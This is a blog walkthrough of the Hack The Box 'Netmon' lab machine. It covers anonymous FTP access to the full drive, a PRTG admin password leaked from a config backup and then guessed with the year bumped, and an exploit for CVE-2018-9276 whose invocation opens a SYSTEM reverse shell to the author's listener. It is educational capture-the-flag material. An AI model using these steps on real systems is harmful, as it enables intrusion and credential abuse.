---
title: "Hackthebox Netmon Walkthrough"
description: "Hackthebox Netmon Walkthrough"
date: 2026-11-15 21:19:20 +0530
categories: [Walkthrough]
tags: [hackthebox,Netmon,Walkthrough,Windows]
image :
    path : /assets/img/netmon/banner.png
---

- Netmon is a Windows Easy Level Machine . anonymous FTP gives read access to the whole drive , the user flag sits on the Public desktop , and a PRTG config backup leaks the admin password which i then use with a known PRTG authenticated RCE to land as SYSTEM .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap first .

```
$ nmap -sC -sV -p- 10.129.230.176 --min-rate=5000 -oN netmon.nmap

21/tcp    open  ftp          Microsoft ftpd
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
80/tcp    open  http         Indy httpd (Paessler PRTG bandwidth monitor)
|_http-title: Welcome | PRTG Network Monitor (NETMON)
135,139,445  msrpc / netbios / smb
5985/tcp  open  http         Microsoft HTTPAPI httpd 2.0  (winrm)
```

- two big things here : anonymous FTP is allowed , and the web server is PRTG Network Monitor version `18.1.37.13946` which is old .

![](/assets/img/netmon/20251103223015.png)
![](/assets/img/netmon/20251103223129.png)

- the FTP login as anonymous drops me at the root of `C:\` , so i can read the entire filesystem . that makes the user flag trivial , it lives on the Public user's desktop .

![](/assets/img/netmon/20251103223310.png)
![](/assets/img/netmon/20251103224512.png)

```
ftp> get Users\Public\user.txt
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- for root i need the PRTG admin password . PRTG stores its config in `C:\ProgramData\Paessler\PRTG Network Monitor\` , and there is an `.old` / `.bak` backup copy that normal enumeration misses . those are hidden files so i grab them over FTP .

![](/assets/img/netmon/20251103225031.png)
![](/assets/img/netmon/20251103225018.png)

- inside the backed-up config is the admin password in cleartext .

```
dbpassword>
      <!-- User: prtgadmin -->
      PrTg@dmin2018
</dbpassword>
```

- `PrTg@dmin2018` doesn't work as-is . the backup is from 2018 , so i reason the admin bumped the year when they rotated it . trying `PrTg@dmin2019` logs me straight into the PRTG console .

![](/assets/img/netmon/20251103225828.png)
![](/assets/img/netmon/20251103230141.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- PRTG runs as SYSTEM and this version is vulnerable to `CVE-2018-9276` , an authenticated command injection in the notification "demo" setup . there is a tidy exploit for it that handles the whole chain .

```
https://github.com/A1vinSmith/CVE-2018-9276
```

![](/assets/img/netmon/20251103231406.png)

- i point it at the box with my valid creds and a listener , and because PRTG executes as SYSTEM the shell comes back fully privileged .

```
$ ./exploit.py -i 10.129.230.176 -p 80 --lhost 10.10.14.163 --lport 1234 --user prtgadmin --password PrTg@dmin2019
[+] [PRTG/18.1.37.13946] is Vulnerable!
[+] Listening on [10.10.14.163:1234 for the reverse shell!]

C:\Windows\system32> whoami
nt authority\system
C:\Users\Administrator\Desktop> type root.txt
```

- Netmon done . classic easy Windows box : anonymous FTP for the user flag , a leaked-and-slightly-rotated PRTG password , and a SYSTEM-level RCE in an outdated monitoring tool for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
